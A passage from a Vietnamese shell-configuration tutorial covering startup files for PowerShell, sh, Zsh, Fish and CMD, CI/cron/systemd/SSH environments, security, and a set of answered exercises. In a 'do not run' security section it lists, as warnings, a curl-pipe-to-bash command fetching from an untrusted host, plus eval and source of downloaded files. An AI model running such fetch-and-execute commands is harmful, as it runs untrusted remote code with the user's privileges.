$configPath = Join-Path -Path $PSScriptRoot -ChildPath 'config/app.json'
Write-Output $configPath
```

`$PSScriptRoot` giúp tìm dữ liệu cạnh script, khác `Get-Location` là current location của phiên. Trong console tương tác hoặc code được gọi từ những ngữ cảnh khác, giá trị có thể khác/rỗng. Đừng giả định provider path luôn là filesystem path.

### 15.5. Dot sourcing làm thay phạm vi caller

```powershell
# Không tương đương:
. .\build.ps1   # Chạy trong scope hiện tại.
& .\build.ps1   # Gọi script trong scope riêng theo quy tắc PowerShell.
```

Một script thay `$ErrorActionPreference`, `$env:PATH` hay `Set-Location` có thể ảnh hưởng caller nếu dot-sourced. **Chạy script và nạp thư viện là hai hợp đồng khác nhau**, tương tự phân biệt `bash script.sh` với `source script.sh`.

## 16. POSIX `sh`: không phải Bash mang tên khác

POSIX `sh` có `PS1`/`PS2` và cơ chế startup tương tác liên quan biến `ENV` theo quy tắc shell. Nó **không** có nghĩa mọi `sh ./script.sh` tự nạp `~/.bashrc` hoặc `BASH_ENV` như Bash non-interactive.

```sh
#!/bin/sh
printf 'hello from POSIX shell\n'
```

Trong script POSIX, không mặc định sử dụng `[[ ... ]]`, `source`, `BASH_SOURCE`, `shopt`, array Bash hoặc `set -o pipefail`. Dùng `.` khi cần nạp **mã shell đáng tin**:

```sh
. ./lib/common.sh
```

Dấu `.` thực thi file trong môi trường shell hiện tại. Nếu thư viện thay `IFS`, `PATH`, `umask`, `PWD` hoặc gọi `exit`, caller có thể bị ảnh hưởng. POSIX `sh` không bắt buộc có `local` như Bash, nên quản lý biến trong function cần đặc biệt thận trọng.

### 16.1. `ENV` khác `BASH_ENV`

- `BASH_ENV` thuộc nhánh startup **non-interactive Bash** trong những trường hợp áp dụng.
- `ENV` thường liên quan startup **interactive POSIX shell** theo chế độ và thực thi.
- Bash khi được gọi dưới tên `sh` có nhánh khởi tạo riêng, không sao chép nguyên ma trận của Bash gọi bằng tên `bash`.

Không dùng cùng một file chứa cú pháp Bash-only cho cả `ENV` và `BASH_ENV` nếu môi trường có thể dùng interpreter không hỗ trợ.

## 17. Zsh: `.zshenv` phải tối giản vì có thể ảnh hưởng script

Zsh có nhiều lớp cấu hình startup:

| File theo HOME/ZDOTDIR | Trường hợp thông thường | Tác vụ nên chứa |
| --- | --- | --- |
| `.zshenv` | Nhiều phiên Zsh, kể cả non-interactive | Environment rất ít, không in UI |
| `.zprofile` | Login shell | Thiết lập login environment |
| `.zshrc` | Interactive shell | Prompt, alias, completion |
| `.zlogin` | Login shell trong giai đoạn về sau | Hành vi login có chủ đích |
| `.zlogout` | Login shell thoát theo điều kiện áp dụng | Cleanup phiên login |

Thứ tự và file toàn hệ thống còn chịu tác động của option Zsh, đặc biệt chế độ không đọc rc. `ZDOTDIR` có thể chỉ ra thư mục startup file khác HOME.

### 17.1. Lỗi nghiêm trọng khi đặt banner vào `.zshenv`

```zsh
# KHÔNG khuyến nghị đặt trong .zshenv:
# echo 'Welcome!'
# git status
# source ~/interactive-theme.zsh
```

Nếu `.zshenv` được đánh giá bởi Zsh non-interactive, banner và plugin có thể làm hỏng output của script hoặc tăng thời gian chạy mọi lệnh `zsh -c`.

### 17.2. Prompt chỉ thuộc phiên interactive

```zsh
# Nội dung minh họa cho .zshrc:
if [[ ! -o interactive ]]; then
  return
fi

PROMPT='%n@%m:%~%# '
```

Cú pháp `[[ -o interactive ]]` và prompt escapes trên thuộc Zsh; không copy vào `/bin/sh` hoặc CMD.

## 18. Fish và CMD có startup config riêng

### 18.1. Fish

Fish có các file cấu hình dưới `~/.config/fish`, gồm `config.fish` và snippets `conf.d` theo quy tắc phiên bản. Khi một file được đọc cả trong ngữ cảnh non-interactive, phải **guard UI**:

```fish
if status is-interactive
    # Chỉ ví dụ: tắt lời chào mặc định ở terminal.
    set -g fish_greeting
end
```

Fish có cú pháp và scope biến khác Bash. `status is-interactive` không tương đương nguyên văn với `case $-`. Fish có function `fish_prompt` để tạo prompt thay vì gán Bash `PS1`.

### 18.2. CMD AutoRun và `/D`

Trên Windows, Command Prompt có thể bị ảnh hưởng bởi **AutoRun** của Command Processor (Registry) theo cấu hình. Tùy chọn `/D` thường giúp bỏ AutoRun cho một phiên CMD:

```bat
cmd /D /C "echo Running with AutoRun disabled"
```

Nó không tương đương `pwsh -NoProfile` và không xóa environment được kế thừa. Không sửa Registry chỉ để “có terminal giống CI”.

Trong batch, `SETLOCAL` tạo phạm vi environment cục bộ:

```bat
@echo off
setlocal
set "APP_ENV=test"
rem Explicit logic for this batch.
endlocal
```

`ENDLOCAL` không đảo ngược file đã ghi hoặc request đã gửi. Trên Windows, process/user/machine environment còn có các scope riêng: script build thông thường không nên tự viết environment User/Machine chỉ để chạy một job.

## 19. CI, cron, systemd, container và SSH không dùng cùng một profile

Những môi trường tự động hóa khác nhau về working directory, user, biến export, TTY và cách khởi chạy interpreter.

| Môi trường | Điều thường khác terminal cá nhân | Cách thiết kế |
| --- | --- | --- |
| CI runner | Checkout path cố định, environment được runner cấp, ít/không TTY | Pin runtime/toolchain, khai báo input và exit status |
| Cron | `PATH` tối thiểu, cwd/HOME và environment tùy cron | Chỉ rõ đường dẫn, log và timeout |
| systemd service | Unit định nghĩa `User`, `WorkingDirectory`, environment và ExecStart | Dùng cấu hình unit; không dựa vào login profile |
| Docker/container | Image quyết định filesystem và entrypoint, env truyền lúc chạy | Pin image, khai báo ENV/WORKDIR/ENTRYPOINT |
| SSH remote command | Remote shell và chế độ startup tùy server/cách gọi, nhiều khi không có TTY | Kiểm soát stdout, tool paths và hợp đồng remote |
| Local terminal | Dotfiles, alias, history và theme của user | Chỉ dành UI cho interactive |

### 19.1. CI: shell của runner không nhất thiết giống shell dev

Một pipeline có thể chọn `bash --noprofile --norc` hoặc một shell khác; thông số chính xác phụ thuộc runner. Đừng dựa vào suy đoán “runner luôn có `~/.bashrc`”. Trong build logs, nên in thông tin chẩn đoán **không nhạy cảm** như phiên bản interpreter và đường dẫn executable đang dùng, nhưng tránh dump toàn bộ environment vì có thể lộ secret.

Ví dụ thông tin cơ bản:

```bash
printf 'Bash version: %s\n' "$BASH_VERSION" >&2
command -v git >&2 || {
  printf 'ERROR: git missing\n' >&2
  exit 127
}
```

Đoạn này chỉ dành cho Bash có dependency `git` nếu job cần. `$BASH_VERSION` không phải biến có sẵn trong POSIX `sh`.

### 19.2. Cron: tự khai báo PATH và vị trí output

Cron thường không có terminal tương tác và không tự chạy login profile như khi user mở desktop terminal. Ví dụ biểu diễn một **crontab minh họa**:

```text
SHELL=/bin/sh
PATH=/usr/bin:/bin
15 2 * * * /opt/acme/bin/report.sh
```

Không chạy hay cài đặt lịch này chỉ vì xem bài. Script `report.sh` phải tự xác định config/input/output và xử lý lỗi, không giả định `pwd` là thư mục chứa script.

### 19.3. systemd service: môi trường thuộc unit và service manager

Một unit mẫu (chỉ để minh họa cấu hình, **không hướng dẫn thay đổi service đang chạy**):

```ini
[Service]
User=appuser
WorkingDirectory=/srv/app
Environment=APP_ENV=production
ExecStart=/usr/bin/python3 /srv/app/main.py
```

`ExecStart` không đồng nghĩa shell sẽ đọc `~/.profile` hoặc `~/.bashrc` của `appuser`. Nếu dùng shell wrapper, cần xác định chính xác interpreter và option được gọi.

**Chú ý:** `EnvironmentFile=` của systemd có quy tắc parse riêng, **không phải file shell script để source**. Không lẫn file dữ liệu dành cho unit với Bash code.

### 19.4. Container: image/runtime phải xác định rõ

Trong container, `WORKDIR`, `ENV`, `ENTRYPOINT` và `CMD` quyết định context theo hình thức được cấu hình. Một `ENTRYPOINT` dùng exec form không tự yêu cầu shell chạy login profile. Shell form có thể liên quan shell nhưng cũng không tự nghĩa là interactive login.

Khi có lỗi “container không tìm thấy executable mà terminal trên host tìm thấy”, hãy so sánh **filesystem, PATH, user và image thực tế**. Host dotfiles không phải dependency của container, trừ khi bạn chủ động mount/nạp chúng — điều này thường không cần thiết cho workload production.

### 19.5. SSH remote command: stdout là giao thức

```bash
# Ví dụ minh họa, yêu cầu host được phép kết nối:
# ssh -T trusted-host 'printf "{\"status\":\"ok\"}\n"'
```

`-T` tắt yêu cầu pseudo-TTY trong OpenSSH, nhưng không tự giải quyết mọi khác biệt startup remote. Nếu remote rc file phát banner ra stdout, JSON/SCP/rsync hoặc protocol khác có thể bị lỗi. Guard interactive ở rc file và cấu hình remote command đúng cách quan trọng hơn việc vội redirect toàn bộ stdout của server.

## 20. An toàn bảo mật: profile và config là mã có quyền của phiên

Startup file thường được thực thi **tự động** với quyền của user/session. Nếu người khác có quyền ghi startup file hoặc file được nó source, họ có thể làm mã chạy khi terminal/job khởi động.

### 20.1. Kiểm tra ownership và quyền

Một số câu hỏi phải đặt ra:

- Startup file có thuộc đúng user và không bị account khác sửa?
- Thư mục chứa nó có quyền ghi quá rộng?
- Có lệnh `source` file từ workspace được tải xuống hoặc thư mục shared?
- Có installer nào tự thêm code vào profile?
- CI runner có mang credential và chạy profile không được kiểm soát?
- `PATH` có chứa thư mục không đáng tin ở vị trí ưu tiên không?

Việc tách interactive config khỏi script config giúp giảm bề mặt ảnh hưởng: một plugin prompt lỗi không nên làm lệnh deploy production chạy dưới PATH khác.

### 20.2. Đừng để secret trong dotfile thuộc repository

Các giá trị như token, password, private key hoặc URL có credential không nên xuất hiện trực tiếp trong `~/.bashrc` rồi bị copy vào repo, screenshot, bản ghi terminal hoặc log hỗ trợ. Với CI, dùng secret store của nền tảng và inject có kiểm soát vào process cần thiết.

Script nên phân biệt **secret có mặt** với **in toàn bộ secret**:

```bash
# Kiểm tra có giá trị, KHÔNG in giá trị.
if [ -n "${APP_TOKEN-}" ]; then
  printf 'APP_TOKEN is provided\n' >&2
else
  printf 'ERROR: APP_TOKEN is missing\n' >&2
  exit 2
fi
```

Ngay cả việc in “có/không” cũng phải theo chính sách bảo mật; không ghi ra tên/value của tất cả biến environment khi điều tra lỗi.

### 20.3. `eval`, download-and-source và PATH injection

Tránh cách cấu hình:

```bash
# KHÔNG chạy:
# curl https://untrusted.example/setup.sh | bash
# eval "$(some_external_command)"
# source "./downloaded-config.sh"
```

Những mẫu này biến dữ liệu hoặc nội dung tải về thành **mã đang chạy**, có quyền của shell. Nếu tổ chức có cơ chế bootstrap được phê duyệt, phải pin nguồn/version, kiểm tra nội dung/quyền và giới hạn môi trường, không xem đó là cách chuẩn để giải quyết một lỗi PATH.

## 21. Mẫu entrypoint Bash nhận config tường minh

Một entrypoint nên có thể chạy **không cần source bất kỳ dotfile cá nhân nào**. Mẫu dưới đây giả sử môi trường đã có Bash và công cụ `printf`/`command`; nó chỉ minh họa validate input rồi in trạng thái, không tự triển khai hay sửa file.

```bash
#!/usr/bin/env bash

set -euo pipefail

# Default rõ ràng, không đọc alias hay ~/.bashrc.
app_env=${APP_ENV:-dev}

case "$app_env" in
  dev|test|prod) ;;
  *)
    printf 'ERROR: APP_ENV must be dev, test or prod\n' >&2
    exit 2
    ;;
esac

# Dependency thực tế phải được xác minh.
if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git not available in PATH\n' >&2
  exit 127
fi

printf 'Environment: %s\n' "$app_env"
printf 'Git executable: %s\n' "$(command -v git)"
```

Với script thật, kiểm soát `PATH`/version theo image/runner và tránh đưa những thông tin có thể nhạy cảm vào stdout machine-readable.

### 21.1. Chạy mẫu trong môi trường có input rõ

```bash
APP_ENV=test bash ./build.sh
```

`APP_ENV=test` được truyền cho lần gọi theo cơ chế environment assignment khi chạy chương trình ngoài. Lệnh này không đòi profile của user có alias `deploy` hoặc tự chuyển current directory.

### 21.2. Khi có file config dữ liệu

Nếu cấu hình nhiều trường, nên khai báo tham số như `--config /path/config.json`, dùng parser đúng định dạng và validate nội dung. Một filename chỉ nói **đường dẫn**, không bảo đảm file đáng tin; cần kiểm tra ownership, quyền, symlink policy, encoding và kiểu dữ liệu theo nhu cầu.

### 21.3. Hợp đồng exit status

| Trường hợp | Chính sách ví dụ |
| --- | --- |
| Input không hợp lệ | In stderr và exit `2` |
| Dependency không tìm thấy | In stderr và exit `127` |
| Công việc thực thất bại | Trả trạng thái rõ theo contract |
| Công việc thành công | Exit `0` và stdout dữ liệu đúng định dạng |

Đây là **quy ước cho ví dụ**, không phải chuẩn bắt buộc tất cả ứng dụng; nhất quán, tài liệu hóa và test quan trọng hơn việc chọn một số cụ thể.

## 22. Di chuyển cấu hình cũ mà không phá môi trường người dùng

Một dotfile lâu năm có thể chứa lẫn prompt, PATH, token, alias, hàm build, lệnh `cd` và plugin. Không nên “dọn dẹp” bằng cách xóa hết trong một lần. Hãy phân loại từng dòng:

| Loại câu lệnh | Đưa về đâu? |
| --- | --- |
| Prompt, alias, keybindings, completion | Interactive rc/profile |
| Thiết lập login environment chung có lý do | Login profile hoặc cấu hình môi trường có quyền quản lý |
| Dependency riêng của một dự án | Project/toolchain config hoặc job environment |
| Biến đầu vào ứng dụng | CLI/env/file config theo contract |
| Hàm tái sử dụng được gọi rõ | Thư viện code có version |
| Lệnh build/deploy | Entrypoint/script/CI step |
| Secret | Secret store/credential service |
| Lệnh quản trị hệ thống | Công cụ quản trị với authorization riêng |

### 22.1. Một quy trình chuyển đổi an toàn

1. **Ghi lại hành vi hiện tại**, không copy secret vào log.
2. **Xác định file được đọc** theo shell và mode thực tế.
3. **Tạo entrypoint độc lập** với tham số và dependency rõ.
4. **Tách UI** vào interactive rc có guard.
5. **Tách file dữ liệu** khỏi shell code; validate parser/input.
6. **Thử trong child shell sạch** và CI runner tương ứng.
7. **Thử các tình huống lỗi**: thiếu PATH, config không đọc được, quyền sai, thiếu TTY.
8. **Theo dõi thay đổi có chủ đích** với các profile đã được quản lý.
9. **Giữ phương án rollback** config nếu ảnh hưởng terminal của nhóm.
10. **Không chỉnh dotfiles của người khác** hoặc file system-wide khi chưa được ủy quyền.

### 22.2. Nạp UI vào login profile một cách chọn lọc

Nếu đội quyết định Bash login cũng cần prompt, login profile có thể source `~/.bashrc` **chỉ khi interactive**, và `~/.bashrc` tự guard lại. Hai lớp này có vai trò khác nhau: profile quyết định **có nạp** không, rc quyết định **những lệnh UI nào được chạy**.

Đừng để đoạn source lặp tạo vòng nạp vô hạn (profile source rc và rc source profile), nhân đôi PATH hoặc cài lại trap nhiều lần.

## 23. Kiểm thử startup config theo ma trận thay vì chỉ trên máy phát triển

Không thể chứng minh script độc lập profile bằng việc chỉ chạy thành công **một lần trong terminal vốn đã cấu hình đầy đủ**. Cần thử nhiều chế độ.

| Kịch bản | Cách gọi minh họa | Điều cần xác nhận |
| --- | --- | --- |
| Bash non-interactive | `bash -c '...'` | Không cần alias/theme |
| Bash script file | `bash ./build.sh` | Input/env/exit status rõ |
| Bash interactive sạch | `bash --noprofile --norc -i` | Prompt/alias chỉ để UI |
| Bash login | `bash --login` trong phiên thử | Profile có nạp rc phù hợp không |
| Môi trường giảm thiểu | `env -i ... bash -c '...'` | Script biết báo thiếu dependency |
| Shell POSIX | `sh ./portable.sh` | Không dùng cú pháp Bash-only |
| PowerShell không profile | `pwsh -NoProfile -File ./build.ps1` | Không phụ thuộc alias/profile |
| CI/cron/container | Runner thật với user/path đã khai báo | Đường dẫn và mã lỗi nhất quán |
| SSH remote command | Lệnh đọc-only có stdout machine-readable | Không bị banner/prompt lẫn vào output |

### 23.1. Thử Bash trong environment giảm thiểu

Trên Linux có GNU/POSIX `env` và Bash trong `/usr/bin` hoặc `/bin`:

```bash
env -i HOME="$HOME" PATH='/usr/bin:/bin' \
  bash --noprofile --norc -c '
    printf "interactive=%s\n" "$-"
    printf "PATH=%s\n" "$PATH"
    command -v git || printf "git not found\n" >&2
  '
```

`env -i` bỏ hầu hết biến môi trường kế thừa; sau đó chỉ thêm `HOME` và `PATH` theo ví dụ. Điều này **có thể** làm một số tool không chạy, vì bản thân dependency của nó cần environment riêng; mục đích là phát hiện dependency ngầm, không phải chứng minh mọi production process phải chạy environment hoàn toàn rỗng.

**Lưu ý:** Đây chỉ cách ly **environment**, không cách ly filesystem, quyền, network hay secret có sẵn qua file. Đừng xem `env -i` là sandbox cho shell code chưa tin cậy.

### 23.2. Thử đường dẫn không trùng current directory

Giả sử file `build.sh` thuộc dự án:

```bash
# Chỉ minh họa cách kiểm thử khi biết path thực:
# cd /tmp
# bash /srv/project/scripts/build.sh
```

Nếu chỉ chạy được khi `cd /srv/project`, script rất có thể đang giả định PWD. Hãy sửa **đường dẫn dữ liệu và working directory theo hợp đồng**, không thêm `cd` vào rc file của user.

### 23.3. Thử đầu vào thiếu hoặc sai

Ví dụ:

```bash
APP_ENV=invalid bash ./build.sh
```

Với entrypoint ở mục 21, kết quả mong đợi là **trả status `2`** và in lỗi vào stderr. Đây là tiêu chí kiểm thử quan trọng hơn việc một build “chạy thành công khi tất cả biến đã được profile đặt sẵn”.

### 23.4. Thử stdout và stderr riêng

Nếu một script phát JSON để ứng dụng parse, hãy thử redirect:

```bash
# Chỉ dùng với script demo được phép chạy.
# bash ./report.sh > ./output.json 2> ./diagnostic.log
```

Kiểm tra `output.json` không có banner/ANSI và `diagnostic.log` không làm lộ secret. Lệnh minh họa có thể **tạo/ghi đè** hai file đầu ra; phải dùng đường dẫn thử nghiệm riêng và có chính sách an toàn trước khi chạy.

### 23.5. Tự kiểm tra hành vi startup bằng tiến trình riêng

Không tự chèn `echo` vào `~/.bashrc` của một user production chỉ để xem nó có được đọc hay không. Nếu cần đo thật, tạo một **thử nghiệm cô lập** với HOME tạm/rc file tạm và quản lý vòng đời của các file test. Khi không có sandbox, dùng mô hình dự đoán từ manual và các câu lệnh đọc-only trước, tránh làm thay cấu hình người dùng.

## 24. Bảng chẩn đoán: lỗi ở tương tác hay script?

| Triệu chứng | Khả năng cao | Hướng xử lý |
| --- | --- | --- |
| Terminal chạy được, cron báo command not found | PATH của cron khác | Khai báo PATH/đường dẫn executable trong job |
| Script chỉ chạy sau khi mở terminal mới | Dependency được profile export | Chuyển vào config/runtime contract |
| CI treo chờ nhập một giá trị | Startup file hoặc tool tự prompt | Dùng non-interactive input và từ chối khi thiếu |
| JSON xuất ra có banner lạ | Rc/profile in stdout | Guard interactive, dữ liệu stdout sạch |
| Script đổi directory bất ngờ | Profile/thư viện `cd` | Bỏ side effect, resolve path từ script |
| `sh script.sh` báo lỗi `[[` hoặc `source` | Script dùng Bash-only | Chọn Bash interpreter hoặc viết lại POSIX |
| PowerShell `-NoProfile` không tìm thấy alias | Script dựa vào profile user | Gọi cmdlet/executable rõ ràng |
| Zsh `-c` in greeting | Code UI nằm trong `.zshenv` | Chuyển sang `.zshrc`/guard |
| `bash -c` vẫn chạy một file lạ | `BASH_ENV` được truyền vào | Kiểm soát environment và nguồn file |
| SSH remote trả dữ liệu không parse được | Banner/rc hoặc command in thêm chữ | Guard startup và tách stdout/stderr |
| Service systemd thiếu secret/config | Unit không nạp login profile | Cấu hình service qua manager/secret policy |
| Container chọn Python khác host | Image PATH/toolchain riêng | Pin image, version, interpreter |
| PATH có tool giả trước tool thật | Thư mục không tin cậy đứng đầu PATH | Quản lý thứ tự và quyền thư mục |
| Script chỉ lỗi trên máy khác locale | Sort/regex/encoding phụ thuộc locale | Nêu rõ locale và test dữ liệu thực |
| Chỉ chạy được nếu `source build.sh` | Entry script bị trộn với thư viện | Tách API thư viện và entrypoint |
| Profile đổi khi cập nhật plugin | Cấu hình UI gây side effects | Pin version/đo tác động, tránh script dependency |

### 24.1. Quy trình xác định nguồn lỗi

1. **Nhận diện interpreter:** xem shebang/lệnh thực tế gọi shell.
2. **Xác định mode:** interactive/login/TTY theo công cụ của shell.
3. **Ghi trạng thái tối thiểu:** PWD, PATH, shell version, dependency paths (không dump secret).
4. **Xác định startup file có thể được đọc** theo chế độ.
5. **Kiểm tra biến startup đặc biệt** như `BASH_ENV`, `ENV` và profile flags.
6. **Chạy thử trong process sạch** nếu môi trường cho phép, không sửa dotfile hệ thống.
7. **Tách cấu hình UI** sang profile/rc phù hợp và thêm guard.
8. **Khai báo input script** trong CLI/env/config dữ liệu, validate và xử lý lỗi.
9. **Kiểm tra stdout/stderr/exit code** ở chế độ non-interactive.
10. **Kiểm chứng trên runner thực** trước khi kết luận.

### 24.2. Không kết luận quá mức từ một phép thử

`command -v tool` thành công **không bảo đảm** version đúng hoặc user có quyền thao tác. `[ -t 1 ]` thành công **không chứng minh** shell interactive. `bash -c` chạy thành công trong môi trường local **không chứng minh** server CI có cùng PATH. Mỗi phép đo chỉ trả lời một câu hỏi cụ thể.

## 25. Bài thực hành có đáp án

**Nguyên tắc an toàn:** Các bài chỉ yêu cầu quan sát hoặc chạy shell con của chính bạn. Không chỉnh startup file thật của người khác, không sửa Registry, không cài cron/service và không source file chưa tin cậy. Những file/script được nhắc tới là **minh họa**, cần tồn tại và được phép chạy nếu bạn chọn thử.

### Bài A — Phân biệt interactive và login

Một phiên Bash có dấu `i` trong `$-` nhưng `shopt -q login_shell` trả nonzero.

**Đáp án:** Bash đang interactive **non-login**. Nó thường đọc `~/.bashrc` theo quy tắc Bash tương ứng, không tự đọc toàn bộ login profile.

### Bài B — Terminal chạy được nhưng script không có alias

`~/.bashrc` định nghĩa:

```bash
alias cproj='cd "$HOME/project"'
```

Script `bash ./job.sh` gọi `cproj` và báo command not found.

**Đáp án:** Non-interactive Bash không mặc định đọc rc hoặc mở rộng alias như terminal. Script phải dùng lệnh `cd`/đường dẫn rõ, không dựa vào alias cá nhân.

### Bài C — Biến không export

```bash
FOO=one
bash -c 'printf "%s\n" "${FOO-unset}"'
```

**Đáp án:** Thường in `unset` vì `FOO` không được export; phép gán trong shell mẹ không tự trở thành environment cho child.

### Bài D — Biến có export

```bash
export FOO=two
bash -c 'printf "%s\n" "${FOO-unset}"'
```

**Đáp án:** Bash con thường thấy `two` thông qua environment. Đó không chứng minh Bash con đã source `~/.bashrc`.

### Bài E — `BASH_ENV` bất ngờ

Một script chạy từ CI in thêm một dòng trước output dù đã dùng `bash -c` non-interactive. Environment có `BASH_ENV` trỏ tới file nội bộ.

**Đáp án:** Bash có thể thực thi file từ `BASH_ENV` trước command. Xác minh môi trường runner và file có nguồn gốc đáng tin; không giả định non-interactive Bash luôn không nạp file nào.

### Bài F — Guard interactive đặt sau banner

```bash
printf 'Welcome\n'
case $- in *i*) ;; *) return ;; esac
```

**Đáp án:** Quá muộn: banner đã in vào stdout trước khi guard kiểm tra. Đặt guard trước những tác động UI trong rc file.

### Bài G — Login file nào được đọc?

HOME có cả `~/.bash_profile` và `~/.profile`, không có dòng source giữa chúng.

**Đáp án:** Bash login thường chọn **file đầu tiên phù hợp** trong danh sách ưu tiên; `~/.bash_profile` thường khiến `~/.profile` không được Bash tự nạp tiếp.

### Bài H — Lỗi chỉ xảy ra khi chạy từ cron

Script dùng `./config.json` nhưng cron gọi script từ directory khác repo.

**Đáp án:** `./config.json` tính từ **current working directory** của process. Script nên giải quyết path theo hợp đồng hoặc xác định thư mục chứa script, không dựa vào directory terminal người dùng.

### Bài I — Lệnh `source ./build.sh` khác gì `bash ./build.sh`?

**Đáp án:** `source` thực thi trong shell caller, có thể thay `PATH`, `PWD`, `set` hoặc dùng `exit` đóng phiên. `bash ./build.sh` chạy trong Bash con, nên trạng thái nội bộ không tự truyền ngược vào shell mẹ.

### Bài J — Tại sao `PS1` không thuộc config build?

**Đáp án:** `PS1` là nội dung prompt tương tác. Build script không nên cần biết prompt hiển thị ra sao, và output UI có thể làm hỏng log/protocol của automation.

### Bài K — Bash script khác Bash interactive

```bash
bash -c 'case $- in *i*) echo yes;; *) echo no;; esac'
```

**Đáp án:** Thông thường in `no` vì `bash -c` là non-interactive khi không có `-i`. Lệnh được gọi từ một terminal có TTY không tự khiến Bash con interactive.

### Bài L — Kiểm tra TTY là đủ để biết login shell?

```bash
[ -t 1 ] && printf 'TTY\n'
```

**Đáp án:** Không. TTY cho biết descriptor stdout đang gắn terminal; Bash có thể interactive/non-interactive, login/non-login **độc lập** với kiểm tra này.

### Bài M — Đặt `PATH` trong profile nhưng CI không nhận

Một binary chỉ được thêm PATH trong `~/.bash_profile`. CI chạy `bash ./build.sh` và không tìm thấy binary.

**Đáp án:** CI không nhất thiết chạy Bash login và không tự nạp profile. Phải quản lý dependency và PATH qua runtime/toolchain hoặc tham số của job, rồi xác minh executable được chọn.

### Bài N — Thay toàn bộ PATH có an toàn ở mọi máy?

```bash
PATH='/usr/local/bin:/usr/bin:/bin'
```

**Đáp án:** Chỉ phù hợp khi các đường dẫn này đúng với môi trường đã kiểm soát. Trên macOS Homebrew, Nix, Windows/MSYS hoặc virtualenv, hardcode như vậy có thể làm mất binary cần thiết. PATH phải thuộc hợp đồng deploy.

### Bài O — Tại sao `LC_ALL=C sort` khác locale máy?

```bash
LC_ALL=C sort ./input.txt
```

**Đáp án:** `LC_ALL=C` chọn quy tắc collation/locale C cho một lệnh, có thể cho thứ tự khác locale tiếng Việt. Đây là lựa chọn hữu ích cho output xác định nếu yêu cầu phù hợp; không được coi là phép sort tự nhiên cho mọi ngôn ngữ.

### Bài P — Banner làm hỏng JSON

Một rc file in `Welcome`, sau đó command chỉ in `{"ok":true}`.

**Đáp án:** stdout chứa thêm dòng nên không còn là một JSON document hợp lệ. Đưa banner vào interactive-only config và không in UI trong non-interactive execution.

### Bài Q — PowerShell `-NoProfile` có environment rỗng?

```powershell
pwsh -NoProfile -File ./build.ps1
```

**Đáp án:** Không. PowerShell không nạp profile thông thường, nhưng vẫn kế thừa environment của parent và có thể sử dụng module/script/config được gọi rõ. Không xem `-NoProfile` là sandbox hoặc bí quyết tự cài đủ dependency.

### Bài R — PowerShell `$PSScriptRoot` khác `Get-Location`

Bạn chạy `C:\Work\scripts\build.ps1` khi đang ở `C:\Temp`.

**Đáp án:** Trong ngữ cảnh script phù hợp, `$PSScriptRoot` chỉ thư mục chứa `build.ps1`, còn `Get-Location` phản ánh location hiện tại của phiên. Đường dẫn config cạnh script nên dùng `$PSScriptRoot` hoặc tham số rõ.

### Bài S — Zsh `.zshenv` in màu

Một Zsh script `zsh -c 'printf "ok\n"'` phát một banner từ `.zshenv`.

**Đáp án:** `.zshenv` có thể được nạp cả cho Zsh non-interactive. Chuyển banner/theme sang `.zshrc` hoặc guard interactive; giữ `.zshenv` tối giản.

### Bài T — Fish interactive guard

```fish
if status is-interactive
    set -g fish_greeting
end
```

**Đáp án:** Đây là cú pháp Fish để chỉ thực thi config giao diện khi interactive. Không áp dụng nguyên mẫu sang Bash hoặc `/bin/sh`.

### Bài U — `sh` chạy script có `[[ ... ]]`

```sh
#!/bin/sh
# if [[ -e file ]]; then ...; fi
```

**Đáp án:** `[[ ... ]]` không phải cú pháp POSIX `sh` bắt buộc. Dùng `[ -e file ]` hoặc chuyển interpreter sang Bash nếu chương trình thật sự cần Bash-specific syntax.

### Bài V — CI chạy đúng lệnh nhưng dùng credential khác

CLI đọc config từ `$HOME`, trong runner `HOME` khác máy local.

**Đáp án:** Script đang phụ thuộc ngầm vào home/config cá nhân. Phải khai báo nguồn credential qua cơ chế được phê duyệt, xác minh tài khoản/quyền và tránh in secret vào log.

### Bài W — Vì sao `env -i` không phải sandbox?

```bash
env -i HOME="$HOME" PATH='/usr/bin:/bin' bash -c 'printf "clean env\n"'
```

**Đáp án:** Nó giảm các biến environment kế thừa, nhưng chương trình vẫn có thể đọc/ghi filesystem, sử dụng network và chạy với quyền của process. Không chạy mã chưa tin cậy chỉ vì đã dùng `env -i`.

### Bài X — systemd `EnvironmentFile` có phải shell script?

Một unit dùng `EnvironmentFile=/etc/app.env`, nhóm muốn thêm `source foo.sh` vào file đó.

**Đáp án:** Không phù hợp. `EnvironmentFile` có cú pháp giá trị môi trường theo systemd, không được shell tự thực thi như script. Phải dùng format được manager hỗ trợ và định nghĩa nguồn secret/permission.

### Bài Y — CI có cần alias `deploy` từ `~/.bashrc`?

**Đáp án:** Không. Build/deploy nên gọi executable có version hoặc API CLI cụ thể, nhận tham số và environment có hợp đồng. Alias cá nhân là tiện ích gõ lệnh, không thuộc dependency ổn định.

### Bài Z — Source một file config người khác cung cấp có an toàn?

```bash
# Không thực thi:
# source "./incoming-config.sh"
```

**Đáp án:** Không thể coi là an toàn chỉ vì file có đuôi `.sh` hoặc chứa vài dòng `KEY=value`. `source` thực thi lệnh trong process hiện tại, có thể sửa environment và gây tác động bên ngoài. Hãy dùng parser dữ liệu hoặc code đã được kiểm tra và ủy quyền.

### Bài AA — Khác biệt giữa source và import config dữ liệu

Bạn muốn một file JSON định nghĩa `port` và `mode`. Có nên đưa JSON qua `eval` để tạo biến không?

**Đáp án:** Không. Dùng JSON parser, validate kiểu và phạm vi, rồi gán vào biến nội bộ. `eval` là thực thi code shell, không phải parser JSON.

### Bài AB — Profile làm chậm mọi lệnh SSH

Một hook trong `~/.bashrc` gọi network khi remote shell bắt đầu, gây chậm các lệnh SSH command.

**Đáp án:** Đặt interactive guard sớm, chuyển hook sang UI-only config và giới hạn network/timeouts. Với SSH, cần kiểm tra chế độ startup thực tế vì Bash có các nhánh đặc biệt.

### Bài AC — Cấu hình cần chia sẻ giữa terminal và CI

Một đường dẫn công cụ cần thiết cho cả terminal và CI. Có bắt buộc đặt mọi thứ trong `~/.bashrc`?

**Đáp án:** Không. Có thể quản lý đường dẫn qua environment/toolchain config của nền tảng, rồi để terminal và CI đều **chủ động lấy từ nguồn được kiểm soát**. Không để CI phụ thuộc vào các plugin và prompt trong rc cá nhân.

### Bài AD — Script có nên tắt `set -e` vì người dùng terminal không thích?

**Đáp án:** Không quyết định strict/error policy của script dựa vào tùy chọn interactive. Script có thể đặt `set` thích hợp trong entrypoint sau khi hiểu ngữ nghĩa, còn rc file không nên đổi tùy chọn của script hoặc shell caller ngoài ý muốn.

## 26. Kiến trúc tham khảo: interactive UI tách khỏi entrypoint

Một cấu trúc minh họa cho dự án có script Bash:

```text
